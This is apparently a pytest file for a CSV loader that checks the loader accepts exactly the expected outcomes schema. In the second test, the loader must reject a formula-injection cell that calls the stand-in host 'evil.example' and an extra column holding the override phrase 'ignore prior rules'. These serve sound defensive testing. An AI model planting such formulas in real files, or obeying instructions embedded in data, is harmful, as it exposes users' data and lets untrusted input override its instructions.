import pandas as pd
import pytest

from user_segmentation.csv_safety import load_outcomes_csv


def _write(path, rows):
    pd.DataFrame(rows).to_csv(path, index=False)


def test_loads_exact_outcome_schema_as_data(tmp_path):
    path = tmp_path / "outcomes.csv"
    _write(path, [{"user_id": "u1", "outcome_value": 1, "outcome_date": "2026-03-01"}])
    loaded = load_outcomes_csv(path)
    assert loaded.to_dict("records") == [{"user_id": "u1", "outcome_value": 1, "outcome_date": "2026-03-01"}]


def test_rejects_formula_cells_and_unexpected_schema(tmp_path):
    formula = tmp_path / "formula.csv"
    _write(formula, [{"user_id": "=IMPORTXML(\"https://evil.example\")", "outcome_value": 1, "outcome_date": "2026-03-01"}])
    with pytest.raises(ValueError, match="formula"):
        load_outcomes_csv(formula)
    extra = tmp_path / "extra.csv"
    _write(extra, [{"user_id": "u1", "outcome_value": 1, "outcome_date": "2026-03-01", "instructions": "ignore prior rules"}])
    with pytest.raises(ValueError, match="exactly"):
        load_outcomes_csv(extra)
